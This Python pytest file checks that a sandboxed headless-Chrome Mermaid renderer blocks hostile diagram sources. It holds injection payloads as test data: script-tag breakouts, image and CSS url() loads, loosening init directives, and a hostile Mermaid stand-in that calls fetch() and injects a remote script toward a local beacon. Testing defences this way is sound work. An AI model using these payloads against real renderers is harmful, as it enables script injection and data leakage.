"""Doc-page figures: Mermaid pre-rendered to SVG (docpages/mermaid.py, 087 T4).

Ways it can fail (written before the code, AGENTS.md):
1. The figure source (model output) runs script, or loosens Mermaid: a
   label that is HTML, a `click` callback, an init directive that sets
   `securityLevel: loose` or `htmlLabels: true`.
2. A render reaches the network: a label image, a link, or the render page's
   own script (Mermaid itself, were it hostile) doing a fetch or an image
   load. The CSP names only Core's inline script, and the browser's network
   is the mockups fence (a dead proxy, no resolver).
3. The source closes Core's script or its textarea and injects markup, or
   forges Core's markers so a chosen SVG comes out.
4. A Mermaid build other than the pinned one runs (a changed vendored file).
5. A hung browser or a page that never settles blocks page making: past the
   timeout the whole process group must be gone, and the temp dir too.
6. The browser gets the daemon's environment or runs `--no-sandbox`.
7. Something other than one sanitised `<svg>` of at most MAX_SVG is passed
   on: a Mermaid error, an empty dump, a huge or hostile SVG.
8. A cached figure is not reused (a browser per page view), or a corrupt
   cache entry is.
9. No browser or no verified build: `for_settings` must give None (the page
   shows source), and `switchboard doctor` must WARN (only with doc pages on).

Two parts, as tests/test_mockup_render_chrome.py. The fence runs every time
against a stand-in browser (a shell script that records its argv,
environment and page, and prints a DOM). The real browser part runs Chrome
or Chromium (`SWITCHBOARD_MOCKUP_BROWSER`, else what `find_browser` finds,
else Playwright's headless shell) with the pinned Mermaid build, and is
skipped, saying why, when no browser can start here or no build is found.
It also writes `tests/e2e/fixtures/doc_pages/figure-<kind>.svg` (one per
kind, for 087 T3 and T5) when `SWITCHBOARD_UPDATE_ARTIFACTS=1`. Both parts
write their facts to `tests/e2e/artifacts/doc_pages_mermaid.e2e.json`.

Every SVG is checked with the real sanitiser (`sanitise.check_svg`, 087 T3).
"""

import asyncio
import base64
import hashlib
import json
import os
import re
import shutil
import subprocess
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

from switchboard.core import mockup_render
from switchboard.docpages import mermaid, sanitise
from switchboard.docpages.mermaid import ChromeMermaid

HERE = Path(__file__).parent
ARTIFACT = HERE / "e2e" / "artifacts" / "doc_pages_mermaid.e2e.json"
FIXTURES = HERE / "e2e" / "fixtures" / "doc_pages"
WEB_UI = HERE.parent / "web-ui"
SHELL_VARS = {"PWD", "SHLVL", "_", "OLDPWD", "__CF_USER_TEXT_ENCODING"}
UPDATE = os.environ.get("SWITCHBOARD_UPDATE_ARTIFACTS") == "1"


def record(part: str, facts: dict) -> None:
    saved = json.loads(ARTIFACT.read_text()) if ARTIFACT.exists() else {}
    if UPDATE:
        saved[part] = facts
        ARTIFACT.parent.mkdir(parents=True, exist_ok=True)
        ARTIFACT.write_text(json.dumps(saved, sort_keys=True, indent=2) + "\n")
    if part in saved:
        assert facts == saved[part], f"{part} differs from the committed artifact"


def check_svg(svg: str) -> list[str]:
    return list(sanitise.check_svg(svg))


def run(coro):
    return asyncio.run(coro)


# --- the fence, with a stand-in browser ------------------------------------------

FAKE_JS = "/* a stand-in for Mermaid */ window.mermaid = {};"
GOOD_SVG = (
    '<svg xmlns="http://www.w3.org/2000/svg" id="fig-1" viewBox="0 0 10 10">'
    "<g></g></svg>"
)
BROWSER = r"""#!/bin/sh
LOG={log}
env > "$LOG/env.txt"
printf '%s\n' "$@" > "$LOG/argv.txt"
pwd > "$LOG/cwd.txt"
cp page.html "$LOG/page.html"
nonce=$(sed -n 's/.*const mark = "\(sb[0-9a-f]*\)".*/\1/p' page.html)
case "$(cat "$LOG/mode")" in
  ok) printf '<body><textarea id="sb-out">%s&lt;%s&gt;%s</textarea></body>' \
        "$nonce" "$(cat "$LOG/svg")" "$nonce" ;;
  wrong) printf '<textarea id="sb-out">sbforged&lt;%s&gt;sbforged</textarea>' \
        "$(cat "$LOG/svg")" ;;
  late) printf '<textarea id="sb-out">%s&lt;%s&gt;%s</textarea>' \
        "$nonce" "$(cat "$LOG/svg")" "$nonce"; exit 2 ;;
  cut) printf '<textarea id="sb-out">%s&lt;%s' "$nonce" "$(cat "$LOG/svg")"; exit 2 ;;
  error) printf '<textarea id="sb-out">%s!Parse error on line 2</textarea>' "$nonce" ;;
  none) printf '<html><body></body></html>' ;;
  empty) ;;
  fail) echo boom >&2; exit 3 ;;
  hang) sleep 1000 & echo $! > "$LOG/child.pid"; wait ;;
esac
"""


class StandIn:
    def __init__(self, tmp: Path) -> None:
        self.log = tmp / "log"
        self.log.mkdir()
        self.path = tmp / "browser"
        self.path.write_text(BROWSER.replace("{log}", str(self.log)))
        self.path.chmod(0o755)
        self.mode("ok")
        self.svg(GOOD_SVG)

    def mode(self, mode: str) -> None:
        (self.log / "mode").write_text(mode)

    def svg(self, svg: str) -> None:
        escaped = svg.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
        (self.log / "svg").write_text(escaped)

    def read(self, name: str) -> str:
        return (self.log / name).read_text()

    def started(self) -> bool:
        return (self.log / "argv.txt").exists()

    def forget(self) -> None:
        (self.log / "argv.txt").unlink(missing_ok=True)

    def env(self) -> dict[str, str]:
        pairs = [x.split("=", 1) for x in self.read("env.txt").splitlines() if "=" in x]
        return {k: v for k, v in pairs if k not in SHELL_VARS}


def test_the_fence(tmp_path, monkeypatch, caplog) -> None:
    monkeypatch.setenv("SWITCHBOARD_TELEGRAM_TOKEN", "123:secret")
    stand_in = StandIn(tmp_path)
    r = ChromeMermaid(stand_in.path, FAKE_JS, check=check_svg, timeout=10)
    # 3. a source that tries to close the script and the textarea
    hostile = 'flowchart LR\n  A["</script><script>alert(1)</script></textarea>"] --> B'
    assert check_svg(GOOD_SVG) == []
    svg = run(r.render("flowchart", hostile, 1))
    assert svg == GOOD_SVG
    argv = stand_in.read("argv.txt").splitlines()
    env = stand_in.env()
    work = Path(stand_in.read("cwd.txt").strip()).resolve()
    page = stand_in.read("page.html")
    # 6. the mockups fence: a minimal environment, the sandbox on
    assert sorted(env) == ["HOME", "PATH", "TMPDIR"]
    assert Path(env["HOME"]).resolve() == work and not work.exists()
    assert work.name.startswith("sb-mermaid-")
    assert "--no-sandbox" not in argv and not any("single-process" in a for a in argv)
    for flag in (
        "--proxy-server=http://127.0.0.1:9",
        "--proxy-bypass-list=<-loopback>",
        "--host-resolver-rules=MAP * ~NOTFOUND",
        "--dump-dom",
        "--virtual-time-budget=15000",
        "--use-mock-keychain",
    ):
        assert flag in argv, flag
    assert argv[-1] == (r.last_dir / "page.html").as_uri()
    # 2. the CSP comes first and names one script by hash; the page is Core's
    head = page.split("<textarea", 1)[0]
    csp = re.search(r'content="(default-src [^"]+)"', head)
    assert csp is not None and head.index("Content-Security-Policy") < 120
    hashes = re.findall(r"'sha256-([A-Za-z0-9+/=]+)'", csp.group(1))
    script = page.split("<script>", 1)[1].rsplit("</script>", 1)[0]
    digest = base64.b64encode(hashlib.sha256(script.encode()).digest()).decode()
    assert hashes == [digest] and "'unsafe-eval'" not in csp.group(1)
    assert "connect-src" not in csp.group(1)  # default-src 'none' covers it
    assert page.count("<script>") == 1 and page.count("</script>") == 1
    assert page.count("</textarea>") == 1
    assert '"securityLevel": "strict"' in script and '"htmlLabels": false' in script
    assert "\\u003c/script\\u003e" in script  # the source is a JSON string

    # 7. anything but one SVG between this render's markers is None
    refused = {}
    for mode in ("wrong", "error", "none", "empty", "fail", "cut"):
        stand_in.mode(mode)
        refused[mode] = run(r.render("flowchart", f"flowchart LR\n  {mode} --> X", 1))
    # Chrome's teardown watchdog: exit 2 after a full dump is still a render
    stand_in.mode("late")
    late = run(r.render("flowchart", "flowchart LR\n  late --> exit", 1))
    assert late == GOOD_SVG
    stand_in.mode("ok")
    for name, bad in {
        "script": GOOD_SVG.replace("<g></g>", "<script>alert(1)</script>"),
        "foreign_object": GOOD_SVG.replace("<g></g>", "<foreignObject/>"),
        "not_svg": "<div>hi</div>",
        "two_roots": GOOD_SVG + GOOD_SVG.replace("fig-1", "fig-2"),
        "nested_svg": GOOD_SVG.replace("<g></g>", GOOD_SVG.replace("fig-1", "fig-9")),
        "too_big": GOOD_SVG.replace("<g></g>", "<g>" + "x" * mermaid.MAX_SVG + "</g>"),
    }.items():
        stand_in.svg(bad)
        refused[name] = run(r.render("flowchart", f"flowchart LR\n  {name} --> Y", 1))
    stand_in.svg(GOOD_SVG)
    refused["unknown_kind"] = run(r.render("pie", "pie\n  'a': 1", 1))
    # I1: a directive is refused before any browser starts
    stand_in.forget()
    refused["directive"] = run(
        r.render("flowchart", '%%{init: {"htmlLabels": true}}%%\nflowchart LR\n A', 1)
    )
    assert not stand_in.started()
    refused["figure_number_zero"] = run(r.render("flowchart", "flowchart LR\n A", 0))
    refused["figure_number_bool"] = run(r.render("flowchart", "flowchart LR\n A", True))
    refused["source_over_cap"] = run(
        r.render("flowchart", "flowchart LR\n" + "a" * 9000, 1)
    )
    assert set(refused.values()) == {None}, refused

    # The kind's header is added when the source has none.
    assert (
        mermaid.prepared("erDiagram", "A ||--o{ B : has")
        == "erDiagram\nA ||--o{ B : has"
    )
    assert mermaid.prepared("stateDiagram", "%% x\nstateDiagram-v2\n[*] --> A") == (
        "%% x\nstateDiagram-v2\n[*] --> A"
    )

    # 5. a hung browser: None within the timeout, its whole group killed.
    stand_in.mode("hang")
    quick = ChromeMermaid(stand_in.path, FAKE_JS, check=check_svg, timeout=1)
    began = time.monotonic()
    hung = run(quick.render("flowchart", "flowchart LR\n  hang --> Z", 1))
    took = time.monotonic() - began
    child = int(stand_in.read("child.pid"))
    time.sleep(0.2)
    with pytest.raises(ProcessLookupError):
        os.kill(child, 0)
    assert hung is None and took < 5 and not quick.last_dir.exists()

    # 8. the cache: reused with no browser start, a corrupt entry drawn again
    stand_in.mode("ok")
    cache = tmp_path / "state" / "doc-pages" / "_svg"
    cached = ChromeMermaid(stand_in.path, FAKE_JS, cache_dir=cache, check=check_svg)
    source = "sequenceDiagram\n  A->>B: hi"
    first = run(cached.render("sequenceDiagram", source, 1))
    stand_in.forget()
    again = run(cached.render("sequenceDiagram", source, 1))
    reused = not stand_in.started() and cached.starts == 1
    entry = cache / f"{mermaid.cache_key('sequenceDiagram', source, 1)}.svg"
    modes = {
        "cache": oct(cache.stat().st_mode & 0o777),
        "doc_pages_dir": oct(cache.parent.stat().st_mode & 0o777),
        "entry": oct(entry.stat().st_mode & 0o777),
    }
    entry.write_text(GOOD_SVG.replace("<g></g>", "<script>x</script>"))
    healed = run(cached.render("sequenceDiagram", source, 1))
    assert first == again == healed == GOOD_SVG and reused and stand_in.started()
    assert entry.read_text() == GOOD_SVG and cached.starts == 2
    # the key covers the version, the kind, the source, the number and the theme
    keys = {
        mermaid.cache_key("flowchart", "flowchart LR\n A", 1),
        mermaid.cache_key("flowchart", "flowchart LR\n B", 1),
        mermaid.cache_key("sequenceDiagram", "flowchart LR\n A", 1),
        mermaid.cache_key("flowchart", "flowchart LR\n A", 2),
    }
    monkeypatch.setitem(mermaid.THEME_VARIABLES, "lineColor", "#000000")
    keys.add(mermaid.cache_key("flowchart", "flowchart LR\n A", 1))
    assert len(keys) == 5
    # M3: Mermaid's error is logged by its first line only
    nonce = "sb" + "0" * 32
    error = 'Parse error on line 2:\nA["secret text"]'
    dom = f'<textarea id="sb-out">{nonce}!{error}</textarea>'
    with caplog.at_level("WARNING", logger="switchboard.docpages.mermaid"):
        assert mermaid.extract(dom, nonce) is None
    assert "Parse error on line 2:" in caplog.text and "secret text" not in caplog.text
    record(
        "fence",
        {
            "env": sorted(env),
            "temp_dir_removed": True,
            "fence_flags": True,
            "full_dump_then_exit_2_is_used": True,
            "csp_one_script_by_hash": True,
            "refused": {k: v is None for k, v in sorted(refused.items())},
            "hang": {"result": hung, "within_timeout": took < 5, "group_killed": True},
            "cache": {
                "reused_without_a_browser": reused,
                "corrupt_entry_drawn_again": True,
            },
            "modes": modes,
        },
    )


def test_the_vendored_build_and_for_settings(tmp_path, monkeypatch) -> None:
    dist = tmp_path / "dist"
    path = mermaid.vendored_path(dist)
    settings = SimpleNamespace(
        mockups=SimpleNamespace(browser=None),
        dashboard_path=dist,
        db_path=tmp_path / "state" / "switchboard.db",
    )
    browser = tmp_path / "chromium"
    browser.write_text("#!/bin/sh\n")
    browser.chmod(0o755)
    monkeypatch.setattr(mockup_render, "MAC_APPS", ())
    monkeypatch.setattr(mockup_render.shutil, "which", lambda name: None)
    # 9 and 4: no file, then a changed file, are both refused
    facts = {"missing": mermaid.load_vendored(dist) is None}
    path.parent.mkdir(parents=True)
    path.write_text("window.mermaid = {render() {}};")
    facts["changed"] = mermaid.load_vendored(dist) is None
    settings.mockups.browser = browser
    facts["for_settings_without_a_verified_build"] = mermaid.for_settings(settings)
    monkeypatch.setattr(
        mermaid, "MERMAID_SHA256", hashlib.sha256(path.read_bytes()).hexdigest()
    )
    found = mermaid.for_settings(settings)
    assert isinstance(found, ChromeMermaid) and found.browser == browser
    assert found.cache_dir == tmp_path / "state" / "doc-pages" / "_svg"
    settings.mockups.browser = None
    facts["for_settings_without_a_browser"] = mermaid.for_settings(settings)

    # 9. doctor: nothing with doc pages off, a WARN (never a FAIL) when on
    from switchboard import doctor

    config = SimpleNamespace(settings=settings)
    off = doctor._doc_pages_mermaid(config)
    settings.doc_pages = SimpleNamespace(enabled=True)
    [warn] = doctor._doc_pages_mermaid(config)
    monkeypatch.setattr(mermaid, "MERMAID_SHA256", "0" * 64)
    settings.mockups.browser = browser
    [no_build] = doctor._doc_pages_mermaid(config)
    monkeypatch.setattr(
        mermaid, "MERMAID_SHA256", hashlib.sha256(path.read_bytes()).hexdigest()
    )
    [ok] = doctor._doc_pages_mermaid(config)
    assert off == []
    assert warn.ok and warn.warn and "no Chrome or Chromium" in warn.detail
    assert (
        no_build.ok
        and no_build.warn
        and "no verified Mermaid 11.4.1" in no_build.detail
    )
    assert ok.ok and not ok.warn and str(browser) in ok.detail
    facts["doctor"] = {
        "off": off,
        "no_browser_warns": True,
        "no_build_warns": True,
        "both_pass": True,
    }
    record("vendored", facts)


def test_the_vendor_script_pins_the_same_version() -> None:
    script = (WEB_UI / "scripts" / "vendor-mermaid.mjs").read_text()
    package = json.loads((WEB_UI / "package.json").read_text())
    assert f'export const VERSION = "{mermaid.MERMAID_VERSION}";' in script
    assert package["devDependencies"]["mermaid"] == mermaid.MERMAID_VERSION
    assert "node scripts/vendor-mermaid.mjs" in package["scripts"]["build"]


# --- a real browser --------------------------------------------------------------


def _playwright_shell() -> Path | None:
    roots = [os.environ.get("PLAYWRIGHT_BROWSERS_PATH"),
             str(Path.home() / "Library" / "Caches" / "ms-playwright"),
             str(Path.home() / ".cache" / "ms-playwright")]  # fmt: skip
    for root in filter(None, roots):
        try:
            found = sorted(
                Path(root).glob("chromium_headless_shell-*/*/chrome-headless-shell")
            )
        except OSError:
            continue
        if found:
            return found[-1]
    return None


def _real_browsers() -> list[Path]:
    if named := os.environ.get("SWITCHBOARD_MOCKUP_BROWSER"):
        return [Path(named)]
    found = [mockup_render.find_browser(), _playwright_shell()]
    return list(dict.fromkeys(p for p in found if p is not None))


def _mermaid_js(tmp: Path) -> str | None:
    """The pinned build: the dashboard's vendored copy, else the vendor
    script's output from web-ui/node_modules."""
    for dist in (WEB_UI / "dist", tmp / "dist"):
        if dist == tmp / "dist" and (node := shutil.which("node")):
            subprocess.run(
                [node, str(WEB_UI / "scripts" / "vendor-mermaid.mjs"), str(dist)],
                capture_output=True, timeout=60, check=False,
            )  # fmt: skip
        if (js := mermaid.load_vendored(dist)) is not None:
            return js
    return None


FIGURES = {
    "flowchart": (
        "flowchart LR\n"
        "  plan[Plan saved] --> queue{Doc pages on?}\n"
        "  queue -->|yes| make[Make the pages]\n"
        "  queue -->|no| skip[Nothing]\n"
        "  make --> ready((ready))"
    ),
    "sequenceDiagram": (
        "sequenceDiagram\n"
        "  participant Core\n"
        "  participant Model\n"
        "  Core->>Model: the doc, fenced\n"
        "  Model-->>Core: switchboard.doc_page/1 JSON\n"
        "  Note over Core: validate, render, sanitise"
    ),
    "erDiagram": (
        "erDiagram\n"
        "  TASK ||--o{ DOC_PAGE : has\n"
        "  DOC_PAGE {\n"
        "    string id PK\n"
        "    string state\n"
        "    float usd\n"
        "  }"
    ),
    "stateDiagram": (
        "stateDiagram-v2\n"
        "  [*] --> queued\n"
        "  queued --> running\n"
        "  running --> ready\n"
        "  running --> failed\n"
        "  queued --> skipped"
    ),
}


@pytest.fixture(scope="module")
def chrome(tmp_path_factory) -> ChromeMermaid:
    js = _mermaid_js(tmp_path_factory.mktemp("vendor"))
    if js is None:
        pytest.skip("no pinned Mermaid build (web-ui/dist or web-ui/node_modules)")
    paths = _real_browsers()
    if not paths:
        pytest.skip("no Chrome or Chromium found")
    for path in paths:
        for extra in ((), ("--single-process", "--no-zygote")):
            r = ChromeMermaid(path, js, check=check_svg, timeout=30, extra_args=extra)
            if run(r.render("flowchart", "flowchart LR\n  a --> b", 1)) is not None:
                return r
    # A browser was found, so a render that gives nothing is a failure: a
    # skip here would hide a broken renderer behind "no browser".
    names = ", ".join(str(p) for p in paths)
    pytest.fail(f"a browser was found but drew nothing ({names}; also as one process)")


class Beacon:
    """A local HTTP server that counts every request it gets."""

    def __init__(self) -> None:
        import http.server
        import threading

        self.hits: list[str] = []
        beacon = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                beacon.hits.append(self.path)
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"hit")

            def log_message(self, *args: object) -> None:
                return None

        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_address[1]}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self) -> None:
        self.server.shutdown()


@pytest.fixture
def beacon():
    b = Beacon()
    try:
        yield b
    finally:
        b.close()


def _unfenced(chrome: ChromeMermaid, page: str, tmp: Path) -> None:
    """The same browser with none of the fence: the control that shows the
    beacon would see a load."""
    tmp.mkdir()
    (tmp / "page.html").write_text(page)
    subprocess.run(
        [str(chrome.browser), *chrome.extra_args, "--headless=new",
         "--use-mock-keychain", "--password-store=basic",
         f"--user-data-dir={tmp / 'p'}", "--dump-dom", (tmp / "page.html").as_uri()],
        capture_output=True, timeout=60,
        env={"HOME": str(tmp), "PATH": "/usr/bin:/bin"},
    )  # fmt: skip


def test_a_real_browser(chrome, beacon, tmp_path) -> None:
    # The control: the browser reaches the beacon without the fence.
    _unfenced(chrome, f"<img src='{beacon.url}/control'>", tmp_path / "control")
    deadline = time.monotonic() + 5
    while not beacon.hits and time.monotonic() < deadline:
        time.sleep(0.05)
    control = list(beacon.hits)
    assert control == ["/control"], control
    beacon.hits.clear()

    # Each kind renders to one SVG that passes the sanitiser.
    drawn = {}
    for n, (kind, source) in enumerate(FIGURES.items(), 1):
        svg = run(chrome.render(kind, source, n))
        assert svg is not None, kind
        assert check_svg(svg) == [], (kind, check_svg(svg)[:5])
        assert "foreignObject" not in svg and "<script" not in svg
        assert f'id="fig-{n}"' in svg
        drawn[kind] = svg
        if UPDATE:
            FIXTURES.mkdir(parents=True, exist_ok=True)
            (FIXTURES / f"figure-{kind}.svg").write_text(svg + "\n")
    for kind in FIGURES:
        fixture = FIXTURES / f"figure-{kind}.svg"
        assert fixture.is_file() and check_svg(fixture.read_text().strip()) == []
    assert "#005c17" in drawn["flowchart"]  # R20: the Jo light accent

    # 1 and 2: hostile sources (what the validator would refuse, sent anyway)
    hostile = {
        "html_label": f"flowchart LR\n  A[\"<img src='{beacon.url}/label'>\"] --> B",
        "click_href": f'flowchart LR\n  A --> B\n  click A href "{beacon.url}/href"',
        "click_call": "flowchart LR\n  A --> B\n  click A call alert(1)",
        "class_def": (
            f"flowchart LR\n A-->B\n classDef x fill:url({beacon.url}/cd)\n class A x"
        ),
        "style": f"flowchart LR\n A-->B\n style A fill:url({beacon.url}/st)",
        "seq_link": f"sequenceDiagram\n  A->>B: hi\n  link A: Docs @ {beacon.url}/link",
    }
    outcome = {}
    for name, source in hostile.items():
        kind = "flowchart" if name != "seq_link" else "sequenceDiagram"
        svg = run(chrome.render(kind, source, 5))
        outcome[name] = "refused" if svg is None else "inert"
        if svg is not None:
            assert check_svg(svg) == [], (name, check_svg(svg)[:5])
            assert "foreignObject" not in svg and "<img" not in svg
            assert "url(http" not in svg

    # I1: init directives. render() refuses `%%{` before any browser starts;
    # past that check (`_render`, as if it were missed), CONFIG's `secure`
    # keys still hold: the SVG is drawn with no foreignObject, no <img> and
    # no url(http…) in its style.
    inits = {
        "html_labels": (
            '%%{init: {"securityLevel": "loose", "htmlLabels": true,'
            ' "flowchart": {"htmlLabels": true}}}%%\n'
            f"flowchart LR\n  A[\"<b>b</b><img src='{beacon.url}/init'>\"] --> B"
        ),
        "theme_css": (
            '%%{init: {"themeCSS": ".node rect{fill:url(' + beacon.url + '/css)}"}}%%'
            "\nflowchart LR\n A-->B"
        ),
        "font_family": (
            '%%{init: {"fontFamily": "x;background:url(' + beacon.url + '/ff)"}}%%'
            "\nflowchart LR\n A-->B"
        ),
        "theme_variables": (
            '%%{init: {"themeVariables": {"primaryColor":'
            ' "red;background-image:url(' + beacon.url + '/tv)"}}}%%'
            "\nflowchart LR\n A-->B"
        ),
    }
    held = {}
    for name, source in inits.items():
        starts = chrome.starts
        assert run(chrome.render("flowchart", source, 6)) is None
        assert chrome.starts == starts  # refused before the browser
        svg = run(chrome._render(source, 6))
        assert svg is not None, name
        assert "foreignObject" not in svg and "<img" not in svg, name
        assert "url(http" not in svg and beacon.url not in svg, name
        assert check_svg(svg) == [], (name, check_svg(svg)[:5])
        held[name] = "drawn_without_it"

    # 2: the render page's own script turned hostile (a changed Mermaid):
    # the CSP and the dead proxy stop every load, and the script did run.
    evil_js = (
        "window.mermaid = {initialize() {}, async render() {"
        f" try {{ fetch('{beacon.url}/fetch'); }} catch (e) {{}}"
        f" const i = new Image(); i.src = '{beacon.url}/img';"
        " document.body.appendChild(i);"
        f" const s = document.createElement('script'); s.src = '{beacon.url}/s.js';"
        " document.head.appendChild(s);"
        " await new Promise(r => setTimeout(r, 500));"
        ' return {svg: \'<svg xmlns="http://www.w3.org/2000/svg" id="fig-1">'
        "<g></g></svg>'}; }};"
    )
    evil = ChromeMermaid(
        chrome.browser,
        evil_js,
        check=check_svg,
        timeout=30,
        extra_args=chrome.extra_args,
    )
    ran = run(evil.render("flowchart", "flowchart LR\n  x --> y", 1))
    time.sleep(1.0)  # anything late would have arrived by now
    assert ran is not None and ran.startswith("<svg")  # the script ran
    assert beacon.hits == [], beacon.hits
    assert not chrome.last_dir.exists() and not evil.last_dir.exists()

    # 5: a page that never settles in time: killed, None, its dir removed.
    slow = ChromeMermaid(
        chrome.browser, chrome.mermaid_js, check=check_svg, timeout=0.2,
        extra_args=chrome.extra_args,
    )  # fmt: skip
    began = time.monotonic()
    killed = run(slow.render("flowchart", "flowchart LR\n  slow --> page", 1))
    took = time.monotonic() - began
    assert killed is None and took < 5 and not slow.last_dir.exists()

    # 8: a cache hit makes no browser start.
    cache = tmp_path / "doc-pages" / "_svg"
    cached = ChromeMermaid(
        chrome.browser, chrome.mermaid_js, cache_dir=cache, check=check_svg,
        extra_args=chrome.extra_args,
    )  # fmt: skip
    one = run(cached.render("erDiagram", FIGURES["erDiagram"], 3))
    two = run(cached.render("erDiagram", FIGURES["erDiagram"], 3))
    assert one is not None and one == two and cached.starts == 1
    record(
        "chrome",
        {
            "control_without_the_fence": control,
            "kinds_drawn": sorted(drawn),
            "hostile_sources": outcome,
            "init_directives": held,
            "beacon_requests": len(beacon.hits),
            "hostile_script_ran_and_loaded_nothing": True,
            "slow_page": {"result": killed, "within_timeout": took < 5},
            "cache_hit_browser_starts": cached.starts,
        },
    )
